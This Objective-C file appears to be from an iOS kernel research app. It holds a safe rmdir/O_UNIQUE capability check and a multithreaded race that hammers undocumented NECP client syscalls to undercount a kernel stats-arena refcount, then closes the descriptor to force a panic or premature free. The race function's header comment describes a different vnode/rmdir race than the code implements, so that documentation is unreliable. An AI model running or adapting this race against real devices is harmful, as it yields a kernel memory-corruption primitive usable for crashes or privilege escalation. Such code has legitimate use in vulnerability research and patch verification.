// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v11 probe: NECP client stats-arena refcount race (27.3 release reorder) ----
//
// 27.0.1/27.2: each flow registration with stats holds one reference on the
// fd's active stats arena (flow_registration->stats_arena at +0x98, struct
// necp_arena_info, use_count at nai+0x60).  The reference is released ONLY in
// necp_destroy_client_flow_registration (27.0.1 0xa49ebf4, 291 insn, with the
// inlined "nai->nai_use_count > 0" VERIFY).  That helper is reached:
//   - from necp_client_remove (action 2) -> necp_destroy_client, AFTER the
//     fd_data lock was dropped;
//   - from necp_client_remove_flow (action 18), AFTER the fd_data lock was
//     dropped;
// The matching retain in necp_client_stats_bufreq ("nai_use_count != 0") runs
// INSIDE the fd_data lock during ADD_FLOW (action 17).  Both sides update
// nai+0x60 with a plain ldr/add|sub/str, so a release on client A (holding
// client A's lock, not the fd lock) can overlap a retain on client B (holding
// the fd lock + client B's lock) on the same arena.  A lost update leaves the
// arena use_count below the real number of references.
//
// 27.3 fixes this by moving the stats_arena release under the fd_data lock:
// right after necp_destroy_flow_stats in necp_client_remove_flow,
// necp_client_remove and the necpop_close flow loop (and the add_flow error
// path), and removing it from necp_destroy_client_flow_registration
// (291->274 insn on 27.2->27.3; the "nai->nai_use_count > 0" string moved to
// those callers; the idle check changed from use_count==3 to ==2).
//
// If use_count is undercounted, close(fd) cannot balance the references:
// necp_stats_arenas_destroy(fd, TRUE) releases the fd_data + list refs
// unconditionally (VERIFY(use_count >= 2) for the active arena) and later
// flow releases hit use_count==0 early -> VERIFY("nai->nai_use_count > 0") or
// premature necp_arena_info_free while live flows still hold the arena.
//
// Phase A: capability - two clients on one necp fd, stats flow each (168),
//   REMOVE_FLOW / REMOVE client cleanup.
// Phase B: attempts (12s churn + close each):
//   - 3 client-cycle workers: ADD client -> 4x ADD_FLOW(stats=1) -> REMOVE
//     client (destroy_client releases 4 arena refs outside the fd lock);
//   - 3 flow-cycle workers (own persistent client+flow): REMOVE_FLOW then
//     ADD_FLOW(stats=1) (retain under the fd lock);
//   - 2 scheduler workers: REMOVE with bogus client_id (hits the
//     stats_arena_active->nai_use_count==3 idle check in necp_client_remove
//     and arms necp_close_empty_arenas_tcall);
//   after churn: stop+join, add 2 fresh survivor clients with stats flows,
//   log, then close(fd).  Any undercount should panic in close or during the
//   following client/flow destruction.

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P11_STATS_SIZE 168u
#define P11_CCLIENT_FLOWS 4
#define P11_NCLIENT_WORKERS 3
#define P11_NFLOW_WORKERS 3
#define P11_NSCHED 2
#define P11_NWORKERS (P11_NCLIENT_WORKERS + P11_NFLOW_WORKERS + P11_NSCHED)
#define P11_OFF_FLOW P11_NCLIENT_WORKERS
#define P11_OFF_SCHED (P11_OFF_FLOW + P11_NFLOW_WORKERS)

struct p11_warg {
    int kind;
    int idx;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p11_stop;
static atomic_int g_p11_fd;
static atomic_long g_p11_add_client_ok, g_p11_add_client_err;
static atomic_long g_p11_add_flow_ok, g_p11_add_flow_stats, g_p11_add_flow_err;
static atomic_long g_p11_rm_flow_ok, g_p11_rm_flow_err;
static atomic_long g_p11_rm_client_ok, g_p11_rm_client_err;
static atomic_long g_p11_cycles, g_p11_sched_calls, g_p11_bogus_ok, g_p11_sched_other;

static int p11_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p11_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p11_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p11_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P11_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p11_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p11_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p11_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p11_worker(void *arg) {
    struct p11_warg *wa = (struct p11_warg *)arg;
    int fd = atomic_load(&g_p11_fd);

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 flows with stats, REMOVE client
        while (!atomic_load(&g_p11_stop)) {
            uint8_t cid[16];
            long r = p11_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p11_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p11_add_client_ok, 1);
            for (int k = 0; k < P11_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p11_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p11_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p11_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p11_add_flow_err, 1);
                    break;
                }
            }
            long rr = p11_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p11_rm_client_ok, 1);
            else atomic_fetch_add(&g_p11_rm_client_err, 1);
            atomic_fetch_add(&g_p11_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p11_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p11_stop)) {
            if (have) {
                long rr = p11_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p11_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p11_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p11_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p11_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p11_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p11_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p11_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p11_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p11_stop)) {
            long r = p11_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p11_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p11_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p11_sched_other, 1);
        }
    }
    return NULL;
}

static void p11_reset_counters(void) {
    atomic_store(&g_p11_add_client_ok, 0);
    atomic_store(&g_p11_add_client_err, 0);
    atomic_store(&g_p11_add_flow_ok, 0);
    atomic_store(&g_p11_add_flow_stats, 0);
    atomic_store(&g_p11_add_flow_err, 0);
    atomic_store(&g_p11_rm_flow_ok, 0);
    atomic_store(&g_p11_rm_flow_err, 0);
    atomic_store(&g_p11_rm_client_ok, 0);
    atomic_store(&g_p11_rm_client_err, 0);
    atomic_store(&g_p11_cycles, 0);
    atomic_store(&g_p11_sched_calls, 0);
    atomic_store(&g_p11_bogus_ok, 0);
    atomic_store(&g_p11_sched_other, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe11: start (v11) NECP stats-arena refcount race (unlocked release vs retain)"];

    // ================= Phase A: capability =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe11: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p11_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p11_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe11: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p11_uuid_nonzero(c1), r2, e2, p11_uuid_nonzero(c2), !p11_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p11_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su1 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p11_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                uint64_t su2 = 0;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe11: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p11_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p11_uuid_nonzero(b2 + 16), su2 != 0];
                if (f1 == 0 && p11_uuid_nonzero(b1 + 16)) {
                    long rr = p11_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe11: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p11_uuid_nonzero(b2 + 16)) {
                    long rr = p11_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe11: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p11_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p11_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe11: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
        }
    }

    // ================= Phase B: race attempts =================
    {
        enum { P11_ATTEMPTS = 3 };
        for (int attempt = 1; attempt <= P11_ATTEMPTS; attempt++) {
            atomic_store(&g_p11_stop, 0);
            p11_reset_counters();

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe11: B%d necp_open failed errno=%d", attempt, errno];
                usleep(100000);
                continue;
            }
            atomic_store(&g_p11_fd, fd);

            static struct p11_warg wargs[P11_NWORKERS];
            memset(wargs, 0, sizeof(wargs));
            for (int i = 0; i < P11_NWORKERS; i++) {
                wargs[i].idx = i;
                if (i < P11_NCLIENT_WORKERS) wargs[i].kind = 0;
                else if (i < P11_OFF_SCHED) wargs[i].kind = 1;
                else wargs[i].kind = 2;
            }

            int pre_ok = 0;
            for (int i = 0; i < P11_NFLOW_WORKERS; i++) {
                struct p11_warg *wa = &wargs[P11_OFF_FLOW + i];
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p11_add_client(fd, cid);
                int e = errno;
                if (r == 0 && p11_uuid_nonzero(cid)) {
                    memcpy(wa->cid, cid, 16);
                    long f = p11_add_flow(fd, wa->cid, buf);
                    int fe = errno;
                    if (f == 0) {
                        memcpy(wa->regid, buf + 16, 16);
                        pre_ok++;
                    } else {
                        [[ProbeLog shared] log:@"probe11: B%d pre ADD_FLOW flow-worker %d r=%ld e=%d", attempt, i, f, fe];
                    }
                } else {
                    [[ProbeLog shared] log:@"probe11: B%d pre ADD client flow-worker %d r=%ld e=%d", attempt, i, r, e];
                }
            }

            [[ProbeLog shared] log:@"probe11: B%d fd=%d workers=%d client=%d flow=%d sched=%d pre_flow_clients=%d churn=12s",
                attempt, fd, P11_NWORKERS, P11_NCLIENT_WORKERS, P11_NFLOW_WORKERS, P11_NSCHED, pre_ok];

            pthread_t th[P11_NWORKERS];
            int started = 0;
            for (int i = 0; i < P11_NWORKERS; i++) {
                if (pthread_create(&th[i], NULL, p11_worker, &wargs[i]) == 0) started++;
            }

            double t0 = vnl_now();
            double tlast = t0;
            while (started > 0 && (vnl_now() - t0) < 12.0) {
                usleep(250000);
                double tl = vnl_now();
                if (tl - tlast >= 3.0) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe11: B%d t=%.0fs cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld oth=%ld",
                        attempt, tl - t0,
                        (long)atomic_load(&g_p11_cycles),
                        (long)atomic_load(&g_p11_add_client_ok), (long)atomic_load(&g_p11_add_client_err),
                        (long)atomic_load(&g_p11_add_flow_ok), (long)atomic_load(&g_p11_add_flow_stats), (long)atomic_load(&g_p11_add_flow_err),
                        (long)atomic_load(&g_p11_rm_flow_ok), (long)atomic_load(&g_p11_rm_flow_err),
                        (long)atomic_load(&g_p11_rm_client_ok), (long)atomic_load(&g_p11_rm_client_err),
                        (long)atomic_load(&g_p11_sched_calls), (long)atomic_load(&g_p11_sched_other)];
                }
            }

            atomic_store(&g_p11_stop, 241);
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);

            [[ProbeLog shared] log:@"probe11: B%d churn done cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld bogus_ok=%ld oth=%ld",
                attempt,
                (long)atomic_load(&g_p11_cycles),
                (long)atomic_load(&g_p11_add_client_ok), (long)atomic_load(&g_p11_add_client_err),
                (long)atomic_load(&g_p11_add_flow_ok), (long)atomic_load(&g_p11_add_flow_stats), (long)atomic_load(&g_p11_add_flow_err),
                (long)atomic_load(&g_p11_rm_flow_ok), (long)atomic_load(&g_p11_rm_flow_err),
                (long)atomic_load(&g_p11_rm_client_ok), (long)atomic_load(&g_p11_rm_client_err),
                (long)atomic_load(&g_p11_sched_calls), (long)atomic_load(&g_p11_bogus_ok), (long)atomic_load(&g_p11_sched_other)];

            // Add two fresh survivor clients with stats flows so live flow refs
            // exist at close time even if all churn workers ended mid-cycle.
            int survivors = 0;
            for (int i = 0; i < 2; i++) {
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p11_add_client(fd, cid);
                if (r == 0 && p11_uuid_nonzero(cid)) {
                    long f = p11_add_flow(fd, cid, buf);
                    if (f == 0) survivors++;
                }
            }
            [[ProbeLog shared] log:@"probe11: B%d survivors=%d -> closing fd now (undercount should panic/free early)", attempt, survivors];
            close(fd);
            [[ProbeLog shared] log:@"probe11: B%d close(fd=%d) returned cleanly", attempt, fd];
            usleep(300000);
        }
    }

    [[ProbeLog shared] log:@"probe11: all attempts completed without panic"];
}
